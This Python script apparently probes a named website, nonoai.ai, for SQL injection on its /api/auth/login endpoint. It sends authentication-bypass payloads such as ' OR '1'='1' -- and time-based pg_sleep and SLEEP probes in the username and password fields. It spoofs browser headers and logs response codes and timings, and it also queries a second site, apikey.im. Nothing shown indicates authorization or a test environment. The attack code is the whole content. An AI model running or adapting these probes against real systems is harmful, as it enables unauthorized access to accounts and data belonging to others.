#!/usr/bin/env python3
# SQLi probe round3 (245726): nonoai /api/auth/login + public endpoints
import json, time, subprocess, urllib.parse
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUTF='sqli245726_out.txt'
lines=[]
def w(s):
    print(s, flush=True); lines.append(s)
    try: open(OUTF,'w').write("\n".join(lines)+"\n")
    except Exception: pass

def curl(method, url, data=None, headers=None, timeout=30):
    cmd=['curl','-sS','-m',str(timeout),'-X',method,'-H','User-Agent: '+UA,'-w','\n__META__ %{http_code} %{time_total}']
    if data is not None:
        cmd += ['-H','Content-Type: application/json','--data-binary', json.dumps(data)]
    for h in (headers or []): cmd += ['-H',h]
    cmd.append(url)
    t0=time.time()
    try:
        r=subprocess.run(cmd,capture_output=True,timeout=timeout+15)
        out=r.stdout.decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e), time.time()-t0
    if '\n__META__ ' in out:
        body,_,meta=out.rpartition('\n__META__ ')
        p=meta.split()
        code=int(p[0]) if p and p[0].isdigit() else 0
        dt=float(p[1]) if len(p)>1 else 0.0
        return code, body.strip()[:500], dt
    return -2, out[:300], time.time()-t0

def show(tag, st, b, dt):
    w(f"[{tag}] {st} {dt:.2f}s :: {b[:400]!r}")

N='https://nonoai.ai'
HDR=['Origin: '+N,'Referer: '+N+'/']
w("SQLI245726 R3 START " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
st,b,dt=curl('GET', N+'/api/health'); show('health', st,b,dt)
st,b,dt=curl('GET', N+'/api/public/site-config?slug=&host=nonoai.ai'); show('siteconfig', st,b,dt)
# baselines
for tag,u,p in [('base_admin','admin','x'),('base_nouser','zz_nouser_245726','x'),('empty','','')]:
    st,b,dt=curl('POST', N+'/api/auth/login', data={'username':u,'password':p}, headers=HDR)
    show('login_'+tag, st,b,dt); time.sleep(1.0)
# SQLi payloads
pl=[
 ('q_admin',"admin' -- ",'x'),
 ('q_admin2',"admin' --",'x'),
 ('or_true',"' OR '1'='1' -- ",'x'),
 ('or_true2',"' OR 1=1 -- ",'x'),
 ('quote',"zz'",'x'),
 ('pg_sleep',"admin' AND (SELECT 1 FROM pg_sleep(3)) IS NOT NULL -- ",'x'),
 ('mysql_sleep',"admin' AND SLEEP(3) -- ",'x'),
 ('pw_sqli',"admin', 'x' -- ",'x'),
 ('pw_or',"admin","' OR '1'='1' -- "),
]
for tag,u,p in pl:
    st,b,dt=curl('POST', N+'/api/auth/login', data={'username':u,'password':p}, headers=HDR)
    show('sqli_'+tag, st,b,dt); time.sleep(1.0)
# mysql/pg boolean error probe on password field
for tag,u,p in [('pw_quote','admin',"'"),('pw_sleep','admin',"x' AND (SELECT 1 FROM pg_sleep(3)) IS NOT NULL -- ")]:
    st,b,dt=curl('POST', N+'/api/auth/login', data={'username':u,'password':p}, headers=HDR)
    show('sqli_'+tag, st,b,dt); time.sleep(1.0)
# apikey.im public home
st,b,dt=curl('GET', 'https://www.apikey.im/api/public/home', timeout=40); show('apk_home', st,b,dt)
w("SQLI245726 DONE " + time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()))
